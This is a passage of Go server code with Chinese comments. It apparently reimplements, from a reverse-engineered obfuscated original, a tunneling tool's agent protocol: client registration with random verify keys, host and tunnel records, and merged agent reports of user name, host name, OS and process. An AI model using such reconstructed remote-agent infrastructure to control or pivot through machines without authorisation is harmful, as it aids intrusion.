			if h.Id == 0 || appStore.Hosts[h.Id] == nil {
				if h.Id == 0 {
					h.Id = appStore.nextHost
					appStore.nextHost++
				}
			}
			h.Client = client
			cp := h
			appStore.Hosts[h.Id] = &cp
			_ = appStore.saveHostRowLocked(&cp)
			appStore.mu.Unlock()
			ack(true)
		case "task":
			raw, err := readProtoFrame(br)
			if err != nil {
				return
			}
			var t Tunnel
			if err := json.Unmarshal(raw, &t); err != nil {
				ack(false)
				return
			}
			appStore.mu.Lock()
			if t.Id == 0 {
				t.Id = appStore.nextTunnel
				appStore.nextTunnel++
			}
			t.Client = client
			cp := t
			appStore.Tunnels[t.Id] = &cp
			_ = appStore.saveTunnelRowLocked(&cp)
			appStore.mu.Unlock()
			ack(true)
		case "stus":
			// 原版回一段状态 JSON 帧；字段结构未还原，先忽略保活。
			log.Printf("listener %d: client %d stus (reply not implemented)", l.Id, client.Id)
		default:
			return
		}
	}
}

// agentConfRegister 处理 conf 命令的 JSON 帧：注册新 Client（或复用已有 Id）、分配 16 位随机
// VerifyKey，回 1B 0x01 + 16B VerifyKey（130 实测）。返回是否成功（失败时已回 0 字节）。
func agentConfRegister(conn net.Conn, br *bufio.Reader, l *Listener, client *Client) bool {
	raw, err := readProtoFrame(br)
	if err != nil {
		return false
	}
	var in Client
	if err := json.Unmarshal(raw, &in); err != nil {
		_, _ = conn.Write([]byte{0}) // WriteAddFail
		return false
	}
	in.NoStore = false
	appStore.mu.Lock()
	if in.Id == 0 {
		in.Id = appStore.nextClient
		if in.Id == 0 {
			in.Id = 1
		}
	}
	if in.Id >= appStore.nextClient {
		appStore.nextClient = in.Id + 1
	}
	// NewClient：分配 16 位随机 VerifyKey，Status/IsConnect 置 true（130 实测）。
	// Kali 实测：Addr 取连接对端 IP（忽略 conf JSON 里的 Addr）、Location 按 IP 归属（内网="本地局域网"），
	// Flow/Rate 初始化为非 nil（Rate 序列化为 {"SyTK24dhQY2":0}）。
	in.VerifyKey = randomVerifyKey()
	in.Status = true
	in.IsConnect = true
	if ra := conn.RemoteAddr(); ra != nil {
		host := ra.String()
		if h, _, err := net.SplitHostPort(host); err == nil {
			host = h
		}
		in.Addr = host
		in.Location = locationForIP(host)
	}
	in.Flow = &Flow{}
	in.Rate = &ClientRate{}
	cp := in
	appStore.Clients[in.Id] = &cp
	_ = appStore.saveClientRowLocked(&cp)
	appStore.mu.Unlock()
	// 原版：WriteAddOk（1 字节）→ 写回新的 VerifyKey（16 字节原文）。
	if _, err := conn.Write([]byte{1}); err != nil {
		return true
	}
	if _, err := conn.Write([]byte(cp.VerifyKey)); err != nil {
		return true
	}
	log.Printf("listener %d: client %d conf registered key=%s", l.Id, cp.Id, cp.VerifyKey)
	cpCopy := cp
	go notifyNewClientOnline(&cpCopy)
	return true
}

// mergeClientReport 把 agent 上报的 Client JSON 合并到已存在记录（保留 Id/VerifyKey）。
func mergeClientReport(dst, in *Client) {
	if in.Tp != "" {
		dst.Tp = in.Tp
	}
	if in.Addr != "" {
		dst.Addr = in.Addr
	}
	if in.LocalIP != "" {
		dst.LocalIP = in.LocalIP
	}
	if in.UserName != "" {
		dst.UserName = in.UserName
	}
	if in.HostName != "" {
		dst.HostName = in.HostName
	}
	if in.Location != "" {
		dst.Location = in.Location
	}
	if in.OsName != "" {
		dst.OsName = in.OsName
	}
	if in.ProcessName != "" {
		dst.ProcessName = in.ProcessName
	}
	if in.Remark != "" {
		dst.Remark = in.Remark
	}
	if in.VerifyKey != "" {
		dst.VerifyKey = in.VerifyKey
	}
}

// md5HexString 返回字符串 MD5 的 32 字节小写 hex（原版 OALJw12472）。
func md5HexString(s string) string {
	h := md5.Sum([]byte(s))
	return hex.EncodeToString(h[:])
}

// randomVerifyKey 生成 16 位 [A-Za-z0-9] 随机串（NewClient 生成的 VerifyKey，130 样例同形态）。
func randomVerifyKey() string {
	const alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
	b := make([]byte, 16)
	if _, err := rand.Read(b); err != nil {
		for i := range b {
			b[i] = byte(i * 7)
		}
	}
	for i := range b {
		b[i] = alphabet[int(b[i])%len(alphabet)]
	}
	return string(b)
}

// locationForIP 复刻原版客户端 Location 赋值（Kali 实测：内网/回环 IP → "本地局域网"）。
func locationForIP(ipStr string) string {
	ip := net.ParseIP(ipStr)
	if ip == nil {
		return ""
	}
	if ip.IsPrivate() || ip.IsLoopback() || ip.IsLinkLocalUnicast() || ip.IsUnspecified() {
		return "本地局域网"
	}
	return ""
}
